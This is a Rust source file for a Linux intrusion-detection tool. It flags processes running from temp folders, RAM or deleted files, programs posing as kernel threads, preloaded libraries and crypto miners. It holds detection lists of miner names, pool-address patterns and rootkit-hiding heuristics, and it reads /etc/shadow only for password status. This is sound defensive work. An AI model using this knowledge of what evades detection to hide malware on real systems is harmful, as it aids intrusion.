/*
 * Copyright (c) 2026.
 * Created by Andy Pangaribuan
 *
 * This product is protected by copyright and distributed under
 * licenses restricting copying, distribution and decompilation.
 * All Rights Reserved.
 */

//! `sq linux intrusion` — signs that somebody is already in.
//!
//! Some signs show by themselves: a program that runs from `/tmp`, from RAM or from a file that was deleted, a program
//! that poses as a part of the kernel, a library forced into every program, a SUID program or a login program that is not
//! what a package installed, and a cron job, service or login script that loads code from elsewhere and runs it.
//!
//! The rest needs a memory. `update` records what is there today (SSH keys, accounts, sudo rules, cron jobs, services,
//! login rules) in `/var/lib/sq/baseline.json`; from then on the review says exactly what is new, changed or gone. Files
//! that a package brought, and that are as the package brought them, are never a finding: updates change them all the
//! time.
//!
//! The first rule here is to be quiet on a healthy server: a warning that is wrong three times is not read the fourth
//! time. So every sign is judged by the owner, the age and the place, and what is normal for an installer, a build or
//! a container is left out or only mentioned.
//!
//! Whoever is root can hide from all of this, and can change the baseline: a quiet review is a good sign, not a proof.
//! A suspicious line is never printed, only where it is: there may be a password in it.

mod commands;

use super::jobs::{Here, Named, Script, base, cron_sources, files_in, read_scripts_up_to};
use super::proc::{container_id, container_name, exactly, in_guest_system, proc_lines, service_of};
use super::shell::Language;
use super::sudoers;
use super::sys::{self, Finding, GroupEntry, Level, PasswdEntry, read_script};
use super::users::{self, PwStatus};
use super::{docker, ssh_keys, watch};
use crate::color;
use crate::util::{self, printable};
use commands::{LOADS_FOREIGN_LIBRARY, Sign, TOO_DEEP, forced_libraries, signs, signs_in_script, unit_commands, unit_settings, unit_value};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::borrow::Cow;
use std::collections::btree_map::Entry;
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::Path;

const CMD: &str = "sq linux intrusion";
const BASELINE: &str = "/var/lib/sq/baseline.json";
const BASELINE_VERSION: u32 = 1;
const PRELOAD: &str = "/etc/ld.so.preload";
const DEFAULT_KEY_FILES: &str = ".ssh/authorized_keys .ssh/authorized_keys2";
const MINUTE: i64 = 60;
const HOUR: i64 = 3_600;
const DAY: i64 = 86_400;

/// How long the search for SUID files may take: for somebody who waits, for a job that nobody watches, and when the
/// baseline is recorded.
const SEARCH_WAITING: u32 = 2;
const SEARCH_ALONE: u32 = 10;
const SEARCH_RECORDING: u32 = 60;

/// `5 minutes`, `3 hours`, `12 days`
fn span(secs: i64) -> String {
    match secs.max(0) {
        s if s < 2 * MINUTE => "a minute".to_string(),
        s if s < 2 * HOUR => format!("{} minutes", s / MINUTE),
        s if s < 2 * DAY => format!("{} hours", s / HOUR),
        s => format!("{} days", s / DAY),
    }
}

/// `a, b, c and 4 more`
fn some_of(list: &[String], max: usize) -> String {
    if list.len() <= max {
        return list.join(", ");
    }
    format!("{} and {} more", list[..max].join(", "), list.len() - max)
}

fn plural(n: usize, one: &str, many: &str) -> String {
    format!("{} {}", n, if n == 1 { one } else { many })
}

/// Is it one of these words? Long lists of names are one text here, with spaces between them.
fn is_one_of(names: &str, wanted: &str) -> bool {
    names.split_whitespace().any(|n| n == wanted)
}

/// A path as it can be shown: a name can hold characters that move the cursor and hide a line. They become `?`, the way
/// `ls` shows them.
fn shown(path: &str) -> String {
    printable(&path.replace(char::is_control, "?"), 200)
}

/// `look at it: sudo cat '/etc/x'`, unless the path holds characters that a terminal would swallow.
fn look_at(command: &str, path: &str) -> Vec<String> {
    let command = sys::sudo(&format!("{} {}", command, util::shell_single_quote(path)));
    let line = format!("{} {}", color::gray("look at it:"), color::cyan(&command));
    if shown(path) == path { vec![line] } else { Vec::new() }
}

// ---------------------------------------------------------------------------------------------------------------------
// Places
// ---------------------------------------------------------------------------------------------------------------------

/// `/dev/shm` is a folder in RAM; `/run/shm` is its old name.
const SHARED_MEMORY: &[&str] = &["/dev/shm/", "/run/shm/", "/var/run/shm/"];
const TEMP: &[&str] = &["/tmp/", "/var/tmp/"];
const MEMFD: &str = "/memfd:";

fn in_shared_memory(path: &str) -> bool {
    SHARED_MEMORY.iter().any(|d| path.starts_with(d))
}

/// A folder where every account of the server may write.
fn in_temp(path: &str) -> bool {
    TEMP.iter().any(|d| path.starts_with(d)) || in_shared_memory(path)
}

/// `ls` does not show it: a name that starts with a dot somewhere in the path.
fn is_hidden(path: &str) -> bool {
    path.split('/').any(|part| part.len() > 1 && part.starts_with('.') && part != "..")
}

/// Hidden right in `/tmp`, or called `...` or ` ` to be overlooked. Further down a dot is normal
/// (`/tmp/build/node_modules/.pnpm`), and so are the folders that programs written in Rust make (`/tmp/.tmpAb12Cd`).
fn is_hidden_in_temp(path: &str) -> bool {
    let Some(rest) = TEMP.iter().chain(SHARED_MEMORY).find_map(|d| path.strip_prefix(d)) else {
        return false;
    };
    let first = rest.split('/').next().unwrap_or("");
    let from_rust = first.len() == 10 && first.starts_with(".tmp");
    let overlooked = |part: &str| !matches!(part, "" | "." | "..") && part.trim_matches(['.', ' ']).is_empty();
    (first.starts_with('.') && !from_rust) || rest.split('/').any(overlooked)
}

/// No installer and no build works there: RAM, the devices, a hidden folder in `/tmp`.
fn is_odd_place(path: &str) -> bool {
    path.starts_with(MEMFD) || path.starts_with("/dev/") || in_shared_memory(path) || is_hidden_in_temp(path)
}

/// Folders of the system in which nothing hidden is started.
const NOTHING_HIDDEN: &[&str] = &[
    "/bin/",
    "/sbin/",
    "/usr/bin/",
    "/usr/sbin/",
    "/usr/local/bin/",
    "/usr/local/sbin/",
    "/etc/",
    "/boot/",
    "/dev/",
    "/run/",
    "/var/run/",
    "/var/log/",
    "/var/spool/",
    "/var/cache/",
];

/// A hidden program in a folder of the system, or right in `/`. In a home folder a dot is normal (`~/.local/bin`),
/// `/run/user` belongs to the people too, and Pi-hole keeps its own scripts in `/etc/.pihole`.
fn is_hidden_in_system(path: &str) -> bool {
    let of_nobody = !["/run/user/", "/etc/.pihole/"].iter().any(|d| path.starts_with(d));
    path.starts_with("/.") || (is_hidden(path) && of_nobody && NOTHING_HIDDEN.iter().any(|d| path.starts_with(d)))
}

/// Programs that unpack themselves into /tmp and run from there as long as they like: how the path starts, and what it
/// is.
const UNPACKED: &[(&str, &str)] = &[
    ("/tmp/.mount_", "an AppImage"),
    ("/tmp/appimage_extracted_", "an AppImage"),
    ("/tmp/.ape-", "a program that unpacks itself"),
    ("/tmp/.net/", "a packed .NET program"),
    ("/tmp/par-", "a packed Perl program"),
    ("/tmp/onefile_", "a packed Python program"),
    ("/tmp/_MEI", "a packed Python program"),
    ("/tmp/ollama", "Ollama"),
    ("/tmp/prisma", "Prisma"),
    ("/tmp/chrom", "a browser"),
    ("/tmp/.org.chromium.", "a browser"),
    ("/tmp/.com.google.Chrome.", "a browser"),
    ("/tmp/puppeteer", "a browser"),
    ("/tmp/playwright", "a browser"),
    ("/tmp/embedded-p", "a PostgreSQL for tests"),
    ("/tmp/mongo-mem", "a MongoDB for tests"),
    ("/tmp/go-build", "go run"),
    ("/tmp/vscode-", "VS Code"),
    ("/tmp/snap", "snap"),
    ("/tmp/metadata-scripts", "a startup script of Google Cloud"),
    // the container runtime runs a copy of itself from RAM, so that a container can't change the real one
    ("/memfd:runc", "the container runtime"),
    ("/memfd:crun", "the container runtime"),
    ("/memfd:youki", "the container runtime"),
    ("/memfd:lxc-", "the container runtime"),
];

/// Tools that work in /tmp for a moment. What still runs there a day later only took the name.
const AT_WORK: &[(&str, &str)] = &[
    ("/tmp/cargo-", "a build"),
    ("/tmp/rustc", "a build"),
    ("/tmp/rustdoctest", "a build"),
    ("/tmp/bazel", "a build"),
    ("/tmp/gradle", "a build"),
    ("/tmp/nix-", "a build"),
    ("/tmp/pip-", "a build"),
    ("/tmp/npm-", "a build"),
    ("/tmp/Rtmp", "a build"),
    ("/tmp/jenkins", "a Jenkins job"),
    ("/tmp/hudson", "a Jenkins job"),
    ("/tmp/ansible", "Ansible"),
    ("/tmp/.ansible", "Ansible"),
    ("/tmp/selfgz", "an installer"),
    ("/tmp/makeself", "an installer"),
    ("/tmp/apt-", "apt"),
    ("/tmp/mkinitramfs", "the tool that makes the boot image"),
    ("/tmp/dracut", "the tool that makes the boot image"),
];

/// What unpacked itself there or works there, when it is known. `age`: how long the program runs, in seconds.
fn unpacked(path: &str, age: i64) -> Option<&'static str> {
    let path = path.strip_prefix("/var").filter(|p| p.starts_with("/tmp/")).unwrap_or(path);
    let find = |list: &[(&str, &'static str)]| list.iter().find(|(start, _)| path.starts_with(start)).map(|(_, what)| *what);
    // salt-ssh: /var/tmp/.root_1a2b3c_salt
    let salt = || path.split('/').nth(2).filter(|first| first.starts_with('.') && first.ends_with("_salt")).map(|_| "Salt");
    find(UNPACKED).or_else(|| find(AT_WORK).or_else(salt).filter(|_| age < DAY))
}

// ---------------------------------------------------------------------------------------------------------------------
// Running programs
// ---------------------------------------------------------------------------------------------------------------------

/// Flag of a thread of the kernel in `/proc/<pid>/stat` (PF_KTHREAD): a program can take any name, but not this flag.
const KERNEL_THREAD: u64 = 0x0020_0000;
/// The start times there count 1/100 seconds, on every Linux.
const TICKS: i64 = 100;

/// Names that only threads of the kernel have (how they start).
const KERNEL_NAMES: &str = "kworker kthreadd ksoftirqd kswapd kdevtmpfs khugepaged kauditd khungtaskd oom_reaper kcompactd \
    kblockd kintegrityd kthrotld ksmd rcu_ jbd2/ migration/ cpuhp/ irq/ scsi_eh_";
/// The same for names that a program could have too: they count only in brackets, the way `ps` shows a thread of the kernel.
/// `kcached` is none of them, only malware is called that.
const KERNEL_NAMES_IN_BRACKETS: &str = "kcached watchdogd watchdog/ kstrp netns mm_percpu_wq raid5wq card0-crtc ata_sff md \
    edac-poller devfreq_wq kdmflush/ kcryptd kverityd kmpath cryptd loop nvme writeback inet_frag_wq slub_flushwq tpm_dev_wq \
    acpi_thermal_pm ipv6_addrconf zswap-shrink charger_manager ext4-rsv-conver xfs btrfs- bioset crypto psimon kpsmoused \
    idle_inject/ pool_workqueue_release mld nfsd lockd rpciod xprtiod stopper/ kio kirqfd kvm- kdamond";

/// Programs that compute coins for somebody, and how their names start.
const MINERS: &str = "xmrig xmr-stak kinsing minerd cpuminer ccminer cnrig nbminer lolminer srbminer";

fn is_miner(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    MINERS.split_whitespace().any(|m| name.starts_with(m))
}

/// `stratum+tcp://pool.example:3333`, alone or behind `--url=`: the address where a miner gets its work.
fn is_pool(arg: &str) -> bool {
    arg.split('=').any(|part| part.starts_with("stratum") && part.contains("://"))
}

/// The arguments of a miner. `-o pool.example:3333` is the short way to name a pool. Other programs have a `-o` too, so
/// something only a miner needs has to stand next to it: the kind of coin, or the wallet the coins go to.
fn asks_pool(args: &[&str]) -> bool {
    if args.iter().any(|a| is_pool(a) || a.starts_with("--donate-level")) {
        return true;
    }
    let value = |short: &str, long: &str| {
        let of = |(i, a): (usize, &&str)| match a.strip_prefix(long) {
            Some(rest) if !rest.is_empty() => rest.strip_prefix('=').map(str::to_string),
            rest => (rest.is_some() || *a == short).then(|| args.get(i + 1).map(|v| v.to_string())).flatten(),
        };
        args.iter().enumerate().find_map(of)
    };
    let is_address = |a: &String| {
        a.rsplit_once(':')
            .is_some_and(|(host, port)| port.parse::<u16>().is_ok() && host.contains(['.', ':']) && !host.contains(['/', '@']))
    };
    if !value("-o", "--url").is_some_and(|a| is_address(&a)) {
        return false;
    }
    const ALGORITHMS: &[&str] = &["rx", "cn", "argon2", "randomx", "cryptonight", "ghostrider", "kawpow", "astrobwt"];
    let coin = value("-a", "--algo").is_some_and(|a| ALGORITHMS.iter().any(|x| a.starts_with(x)));
    let user = value("-u", "--user").unwrap_or_default();
    // 95 characters for Monero, 42 or more for the others; the name of this machine can follow
    let wallet = user.split(['.', '+', '/']).next().is_some_and(|w| w.len() >= 40 && w.chars().all(|c| c.is_ascii_alphanumeric()));
    let only_theirs = |a: &&str| matches!(a.split('=').next(), Some("--coin" | "--nicehash" | "--rig-id" | "--algo-perf"));
    coin || wallet || args.iter().any(only_theirs) || (!user.is_empty() && args.contains(&"--tls"))
}

/// Does this program compute coins? Somebody who looks for miners has the same words on the command line.
fn mines(program: &str, args: &[&str]) -> bool {
    const READERS: &str = "grep egrep fgrep zgrep rg ps pgrep pkill less vi vim vim.basic nano journalctl awk sed";
    is_miner(program) || (!is_one_of(READERS, program) && asks_pool(args))
}

/// Accounts of build servers: they work in /tmp like a person, all day.
const BUILDERS: &str = "jenkins gitlab-runner buildkite-agent github-runner actions-runner forgejo-runner act_runner teamcity bamboo \
    drone woodpecker";

/// A program that runs, as `/proc` shows it.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Process {
    pub pid: u32,
    pub name: String,
    /// A thread of the kernel itself: it has no program file.
    pub kernel: bool,
    /// Seconds since it was started.
    pub age: i64,
    pub args: Vec<String>,
    /// Its program file, as a path in its own container. `/memfd:x`: it was started from memory.
    pub exe: String,
    /// The file was deleted or replaced while the program runs …
    pub deleted: bool,
    /// … and there is nothing at that path now. (An update leaves the new version there.)
    pub gone: bool,
    /// Not even root may see its program file: in a container that is so for the programs of other accounts.
    pub unseen: bool,
    /// The folder it works in, as a path in its own container, and whether somebody has deleted it.
    pub folder: String,
    pub folder_gone: bool,
    /// The script that its command line names is there; for a name without a folder: in the one it works in.
    pub in_place: bool,
    /// Known only for the ones that need a closer look, like `cgroup`.
    pub uid: Option<u32>,
    pub cgroup: String,
    /// It runs with the account of a build server.
    pub builds: bool,
    /// Its account is one of this server, although it has a high number: a directory gives them such.
    pub local: bool,
}

/// Whose program it is: that decides what is normal.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Owner {
    /// Root, or the account of a service.
    System,
    /// Somebody who logs in, and may try things out in /tmp.
    Person,
    Container,
    /// A complete system of its own (LXC, a virtual machine), with people of its own.
    Guest,
}

impl Process {
    fn owner(&self) -> Owner {
        if container_id(&self.cgroup).is_some() {
            return Owner::Container;
        }
        match self.uid {
            _ if in_guest_system(&self.cgroup) => Owner::Guest,
            Some(uid) if uid > 65_535 && !self.local => Owner::Guest,
            Some(uid) if self.builds || self.local || (1_000..60_000).contains(&uid) => Owner::Person,
            _ => Owner::System,
        }
    }

    /// The name of its program file.
    fn program(&self) -> String {
        let name = self.exe.strip_prefix(MEMFD).unwrap_or(base(&self.exe));
        printable(if name.is_empty() { &self.name } else { name }, 60)
    }

    /// The script it runs, when it is the interpreter of one, and whether its command line gives the full path:
    /// `/tmp/x.sh` of `bash -e /tmp/x.sh`, and of `bash x.sh` in /tmp.
    fn script(&self) -> Option<(String, bool)> {
        let program = self.args.first()?;
        let args: Vec<&str> = self.args[1..].iter().map(String::as_str).collect();
        // whoever starts a program chooses its first word (`exec -a sshd bash x`): the name of the file counts more
        let language = Language::of(base(&self.exe)).or_else(|| Language::of(base(program)))?;
        if language.code(&args).is_some() {
            return None;
        }
        let script = language.script(&args)?;
        if script.starts_with('/') {
            return Some((script.to_string(), true));
        }
        (!self.folder.is_empty()).then(|| (resolve(&format!("{}/x", self.folder), script), false))
    }

    /// The script it runs from a folder where every account may write. A program can go to another folder after its start:
    /// a name without one counts only when the script is there, or when nobody goes to work in such a folder: one that is
    /// hidden, in RAM or deleted.
    fn script_in_temp(&self) -> Option<(String, bool)> {
        let odd_folder = self.folder_gone || is_odd_place(&format!("{}/x", self.folder));
        self.script().filter(|(path, full)| in_temp(path) && (*full || self.in_place || odd_folder))
    }

    /// The name of a kernel thread it took, though it is a program, and whether the kernel has one of that name.
    fn poses_as(&self) -> Option<(&str, bool)> {
        if self.kernel || (self.exe.is_empty() && !self.unseen) {
            return None;
        }
        let starts = |names: &str, name: &str| names.split_whitespace().any(|k| name.starts_with(k));
        // `ps` shows a kernel thread as `[kworker/0:1]`: a program writes the same into its command line
        let first = self.args.first().map_or("", |a| a.trim());
        let shown = first.strip_prefix('[').and_then(|a| a.split(']').next());
        let comm = self.name.trim_start_matches('[');
        if let Some(name) = [shown, Some(comm)].into_iter().flatten().find(|n| starts(KERNEL_NAMES, n)) {
            return Some((name, true));
        }
        let whole = first.strip_prefix('[').and_then(|a| a.strip_suffix(']'));
        let whole = whole.filter(|name| !name.is_empty() && !name.contains(|c: char| c.is_whitespace() || "[]".contains(c)));
        whole.map(|name| (name, starts(KERNEL_NAMES_IN_BRACKETS, name)))
    }

    fn mines(&self) -> bool {
        is_miner(&self.name) || mines(base(&self.exe), &self.args.iter().map(String::as_str).collect::<Vec<_>>())
    }

    /// Worth a closer look: who owns it, and does its file exist again?
    fn is_suspect(&self) -> bool {
        !self.kernel
            && (self.unseen || !self.exe.is_empty())
            && (self.deleted
                || in_temp(&self.exe)
                || is_odd_place(&self.exe)
                || is_hidden_in_system(&self.exe)
                || self.script().is_some_and(|(path, _)| in_temp(&path))
                || self.poses_as().is_some()
                || self.mines()
                || self.name == "dpkg")
    }

    /// dpkg of this server, at work: only root can install something, so another account's program of that name is no
    /// reason to look away. Nor is one that hangs for hours.
    fn installs(&self) -> bool {
        self.name == "dpkg" && self.exe == "/usr/bin/dpkg" && self.uid == Some(0) && self.age < 2 * HOUR && self.owner() == Owner::System
    }
}

/// Name, kernel thread or not, and start time from `/proc/<pid>/stat`. The name can hold spaces and brackets.
fn parse_stat(text: &str) -> Option<(String, bool, i64)> {
    let (open, close) = (text.find('(')?, text.rfind(')')?);
    let fields: Vec<&str> = text.get(close + 1..)?.split_whitespace().collect();
    // a zombie is only an entry in the list: it has ended
    if fields.first() == Some(&"Z") {
        return None;
    }
    let flags: u64 = fields.get(6)?.parse().ok()?;
    Some((text.get(open + 1..close)?.to_string(), flags & KERNEL_THREAD != 0, fields.get(19)?.parse().ok()?))
}

/// Everything that runs, and the folder it works in; the accounts that have a password (never the password hash), those that
/// have a crontab, and the owners of the home folders; and where sshd looks for keys: what it says itself, and what its
/// configuration says for some accounts only (`Match`). `/home/.`: an automounter that brings all of `/home` does it then,
/// but one that brings a folder for each account must not be made to bring them all.
/// Every account can start programs, so none of them may make up a line here (the name of a file can hold a line break,
/// which becomes a `?`) or print without end (a command line can have 2 MB).
const LOOK: &str = r#"find /proc -maxdepth 2 \( -name exe -o -name cwd \) -printf '%f\t%h\t%l\0' | tr '\n\0' '?\n'
printf '%s\0' /proc/[0-9]*/stat /proc/[0-9]*/cmdline | xargs -0 grep -aHm 5 '' | cut -b 1-4000
awk -F: '{ print "shadow\t" $1 ":" ($2 == "" ? "" : $2 ~ /^[!*]/ ? "!" : "x") ":" }' /etc/shadow
find /var/spool/cron/crontabs -maxdepth 1 -type f -printf 'crontab\t%f\0' | tr '\n\0' '?\n'
find /home/. -maxdepth 2 -fstype autofs -prune -o -type d ! -uid 0 -printf 'home\t%U\n' -prune | sort -u
/usr/sbin/sshd -T | sed -n 's/^authorizedkeysfile /keys\t/p'
grep -ihsE '^[[:space:]]*AuthorizedKeysFile[[:space:]=]' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf | sed 's/^[^a-zA-Z]*[a-zA-Z]*[[:space:]=]*/more\t/'
echo @@end"#;

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Look {
    pub processes: Vec<Process>,
    /// The ids of all that were listed, also of what has ended since.
    pub listed: BTreeSet<u32>,
    pub passwords: BTreeMap<String, PwStatus>,
    /// The accounts that have one.
    pub crontabs: Vec<String>,
    /// The ids of those that own a home folder.
    pub homes: BTreeSet<u32>,
    /// `.ssh/authorized_keys /etc/ssh/keys/%u`
    pub key_files: String,
    pub complete: bool,
}

pub fn parse_look(out: &str) -> Look {
    let mut stat: BTreeMap<u32, String> = BTreeMap::new();
    let mut cmdline: BTreeMap<u32, String> = BTreeMap::new();
    for (pid, file, value) in proc_lines(out) {
        // grep prints a value with a newline in it as several lines
        let text = if file == "stat" { &mut stat } else { &mut cmdline }.entry(pid).or_default();
        if !text.is_empty() {
            text.push('\n');
        }
        text.push_str(value);
    }
    let lines = |tag: &'static str| out.lines().filter_map(move |l| l.strip_prefix(tag));
    let links = |tag: &'static str| -> BTreeMap<u32, &str> {
        lines(tag).filter_map(|l| l.split_once('\t')).filter_map(|(pid, link)| Some((pid.parse().ok()?, link))).collect()
    };
    let (exe, folder) = (links("exe\t/proc/"), links("cwd\t/proc/"));
    let known: Vec<(u32, (String, bool, i64))> = stat.iter().filter_map(|(pid, text)| Some((*pid, parse_stat(text)?))).collect();
    // the programs that just read all this are the youngest ones: they started now
    let now = known.iter().map(|(_, (.., start))| *start).max().unwrap_or(0);
    let processes = known.into_iter().filter_map(|(pid, (name, kernel, start))| {
        // no line at all: it started a moment after the list of the files was made
        let link = *exe.get(&pid)?;
        let args: Vec<String> =
            cmdline.get(&pid).map(|c| c.trim_end_matches('\0').split('\0').map(String::from).collect()).unwrap_or_default();
        Some(Process {
            pid,
            name,
            kernel,
            age: (now - start) / TICKS,
            // one that is just ending has no file any more, but no command line either
            unseen: !kernel && link.is_empty() && !args.is_empty(),
            args,
            exe: link.strip_suffix(" (deleted)").unwrap_or(link).to_string(),
            deleted: link.ends_with(" (deleted)") && !link.starts_with(MEMFD),
            folder: folder.get(&pid).map_or("", |f| f.strip_suffix(" (deleted)").unwrap_or(f)).to_string(),
            folder_gone: folder.get(&pid).is_some_and(|f| f.ends_with(" (deleted)")),
            ..Process::default()
        })
    });
    let key_files: Vec<&str> = lines("keys\t").next().or(Some(DEFAULT_KEY_FILES)).into_iter().chain(lines("more\t")).collect();
    Look {
        processes: processes.collect(),
        listed: stat.keys().copied().collect(),
        passwords: users::parse_shadow(&lines("shadow\t").collect::<Vec<_>>().join("\n")),
        crontabs: lines("crontab\t").map(String::from).collect(),
        homes: lines("home\t").filter_map(|uid| uid.parse().ok()).collect(),
        key_files: key_files.join(" "),
        complete: out.lines().any(|l| l == "@@end"),
    }
}

/// `$1 $2 $3 …`: process id, program file and script, in turns. Is there a file at these paths, as the process sees it?
/// Whose is it?
const DETAILS: &str = r#"while [ $# -ge 3 ]; do
  p=$1; f=$2; s=$3; shift 3
  [ -n "$f" ] && [ -e "/proc/$p/root$f" ] && printf '/proc/%s/back:\n' "$p"
  [ -n "$s" ] && [ -f "/proc/$p/root$s" ] && printf '/proc/%s/script:\n' "$p"
  while read -r k v rest; do [ "$k" = Uid: ] && printf '/proc/%s/uid:%s\n' "$p" "${v%%[!0-9]*}"; done < "/proc/$p/status"
  while read -r l; do printf '/proc/%s/cgroup:%s\n' "$p" "$l"; done < "/proc/$p/cgroup"
done"#;

fn load_details(processes: &mut [Process]) {
    let args: Vec<String> = processes
        .iter()
        .filter(|p| p.is_suspect())
        .flat_map(|p| {
            let script = p.script().map(|(path, _)| path);
            [p.pid.to_string(), if p.deleted { p.exe.clone() } else { String::new() }, script.unwrap_or_default()]
        })
        .collect();
    if args.is_empty() {
        return;
    }
    let out = read_script(DETAILS, &args, 10).0;
    add_details(processes, &out);
}

fn add_details(processes: &mut [Process], out: &str) {
    for p in processes.iter_mut().filter(|p| p.is_suspect()) {
        p.gone = p.deleted;
    }
    for (pid, what, value) in proc_lines(out) {
        let Some(p) = processes.iter_mut().find(|p| p.pid == pid) else {
            continue;
        };
        match what {
            "back" => p.gone = false,
            "script" => p.in_place = true,
            "uid" => p.uid = value.parse().ok(),
            _ => {
                p.cgroup.push_str(value);
                p.cgroup.push('\n');
            }
        }
    }
}

/// The programs that run, as sq itself sees them: id → when it was started. `ps`, `ls`, `find` and the shell load the
/// library that `/etc/ld.so.preload` names before anything else, and it can keep files and programs out of what they show.
/// A released sq needs no library.
fn seen_directly() -> BTreeMap<u32, i64> {
    let ids = std::fs::read_dir("/proc").into_iter().flatten().flatten().filter_map(|e| e.file_name().to_str()?.parse::<u32>().ok());
    ids.filter_map(|pid| Some((pid, stat_of(pid)?.2))).collect()
}

fn stat_of(pid: u32) -> Option<(String, bool, i64)> {
    parse_stat(&sys::read_text(format!("/proc/{}/stat", pid)).ok()?)
}

/// So many missing programs were not hidden, the list is not complete.
const HIDDEN_AT_MOST: usize = 20;

/// The programs that ran before the list was made and still run, and that are not in it: (id, name). `None`: too many of
/// them to believe the list.
fn hidden_programs(
    before: &BTreeMap<u32, i64>,
    listed: &BTreeSet<u32>,
    now: &dyn Fn(u32) -> Option<(String, bool, i64)>,
) -> Option<Vec<(u32, String)>> {
    if listed.is_empty() {
        return None;
    }
    let missing = before.iter().filter(|(pid, _)| !listed.contains(pid));
    let still = missing.filter_map(|(pid, start)| now(*pid).filter(|(.., same)| same == start).map(|(name, ..)| (*pid, name)));
    Some(still.collect::<Vec<_>>()).filter(|list| list.len() <= HIDDEN_AT_MOST)
}

/// `/etc/ld.so.preload` as sq itself reads it. `None`: only root may.
fn preload_directly() -> Option<String> {
    match sys::read_text(PRELOAD) {
        Ok(text) => Some(text),
        Err(e) => (e.kind() == std::io::ErrorKind::NotFound).then(String::new),
    }
}

/// How bad it is that a program runs from a folder where every account may write. `None`: normal.
fn temp_level(p: &Process, path: &str) -> Option<Level> {
    let owner = p.owner();
    let of_system = matches!(owner, Owner::System | Owner::Container);
    let odd = is_odd_place(path) || (p.gone && of_system);
    let (warn, fail) = match owner {
        // an installer works there for a moment; nothing else of the system or of a container does
        Owner::System | Owner::Container if odd => (MINUTE, 10 * MINUTE),
        // root is often a person who tries something out
        Owner::System if p.uid == Some(0) => (10 * MINUTE, DAY),
        Owner::System | Owner::Container => (10 * MINUTE, HOUR),
        // people try things out there
        Owner::Person | Owner::Guest if odd => (HOUR, i64::MAX),
        Owner::Person | Owner::Guest => (DAY, i64::MAX),
    };
    if p.age >= fail {
        Some(Level::Fail)
    } else if p.age >= warn {
        Some(Level::Warn)
    } else {
        (odd || of_system).then_some(Level::Info)
    }
}

/// How bad it is that the file of a running program is gone. `None`: normal.
fn gone_level(exe: &str, owner: Owner, age: i64) -> Option<Level> {
    // where no program of a package is, so no update can be the reason
    const NO_PROGRAMS: &[&str] =
        &["/etc/", "/run/", "/var/run/", "/boot/", "/var/www/", "/var/log/", "/var/spool/", "/var/cache/", "/var/mail/"];
    let odd = NO_PROGRAMS.iter().any(|d| exe.starts_with(d));
    match owner {
        // people build and update their own tools all day
        Owner::Person | Owner::Guest => None,
        _ if odd && age >= 10 * MINUTE => Some(Level::Warn),
        _ => Some(Level::Info),
    }
}

/// What is wrong with a running program.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Verdict {
    level: Level,
    /// The first part of the finding's key.
    kind: &'static str,
    /// The program or script, and where it is.
    name: String,
    path: String,
    /// `runs from /dev/shm, a folder in RAM`
    text: String,
}

/// A path in which the names that a program makes up anew at each start are left open: `/tmp/tmp.Xa8kQ2/run` is
/// `/tmp/tmp.*/run`. Else each start would be news.
fn without_random(path: &str) -> String {
    if !in_temp(path) {
        return path.to_string();
    }
    let is_random = |part: &str| {
        let has = |of: fn(&char) -> bool| part.chars().any(|c| of(&c));
        part.len() >= 6
            && part.chars().all(|c| c.is_ascii_alphanumeric())
            && (has(char::is_ascii_digit) && has(char::is_ascii_alphabetic)
                || has(char::is_ascii_uppercase) && has(char::is_ascii_lowercase))
    };
    let (folder, name) = path.rsplit_once('/').unwrap_or(("", path));
    let mut out = String::new();
    for part in folder.split_inclusive(['/', '.', '-', '_']) {
        let word = part.trim_end_matches(['/', '.', '-', '_']);
        out.push_str(if is_random(word) { "*" } else { word });
        out.push_str(&part[word.len()..]);
    }
    format!("{}/{}", out, name)
}

fn judge(p: &Process) -> Option<Verdict> {
    if !p.is_suspect() {
        return None;
    }
    let owner = p.owner();
    let verdict = |level, kind, name: String, text: String| Some(Verdict { level, kind, name, path: p.exe.clone(), text });
    if p.mines() {
        return verdict(Level::Fail, "miner", p.program(), "computes coins for somebody (a crypto miner)".into());
    }
    if let Some((name, is_known)) = p.poses_as() {
        let text = format!("calls itself {}, like a part of the kernel, but it is a program", printable(name, 40));
        return verdict(if is_known { Level::Fail } else { Level::Warn }, "poses-as-kernel", p.program(), text);
    }
    // an older Podman puts its small init program there (`podman run --init`)
    if owner == Owner::Container && p.exe == "/dev/init" {
        return None;
    }
    if in_temp(&p.exe) || is_odd_place(&p.exe) {
        if let Some(what) = unpacked(&p.exe, p.age) {
            let text = format!("runs from {}: that is how {} works", folder(&p.exe), what);
            // people build and test all day
            let shown = p.age >= HOUR && matches!(owner, Owner::System | Owner::Container);
            return if shown { verdict(Level::Info, "", p.program(), text) } else { None };
        }
        let level = temp_level(p, &p.exe)?;
        let kind = if p.exe.starts_with(MEMFD) { "runs-from-memory" } else { "runs-from-tmp" };
        let gone = if p.gone { ", and its file was deleted" } else { "" };
        return verdict(level, kind, p.program(), format!("runs from {}{}", folder(&p.exe), gone));
    }
    // the home folder of an account in a container is often `/`
    if is_hidden_in_system(&p.exe) && !(owner == Owner::Container && p.exe.starts_with("/.")) {
        let level = (owner != Owner::Guest && p.age >= 10 * MINUTE).then_some(Level::Warn)?;
        return verdict(level, "runs-hidden", p.program(), "is a hidden program in a folder of the system".into());
    }
    if let Some((script, full)) = p.script_in_temp().filter(|(s, _)| unpacked(s, p.age).is_none()) {
        let level = if is_odd_place(&script) {
            temp_level(p, &script).filter(|l| *l > Level::Info)
        } else {
            (owner == Owner::System && p.age >= HOUR).then_some(Level::Warn)
        };
        if let Some(level) = level {
            let text = match (p.in_place, full) {
                (true, _) => format!("is a script that runs from {}", folder(&script)),
                (false, true) => format!("is a script that runs from {}, and its file was deleted", folder(&script)),
                // deleted too, or the program went there after its start
                (false, false) => format!("works in {}, and the script it was started with is not there", folder(&script)),
            };
            return Some(Verdict { level, kind: "runs-from-tmp", name: printable(base(&script), 60), path: script, text });
        }
    }
    if p.gone {
        let level = gone_level(&p.exe, owner, p.age)?;
        return verdict(level, "runs-deleted", p.program(), format!("still runs, but its file {} was deleted", printable(&p.exe, 120)));
    }
    None
}

/// `/tmp`, `a hidden folder in /tmp`, `/dev/shm, a folder in RAM`
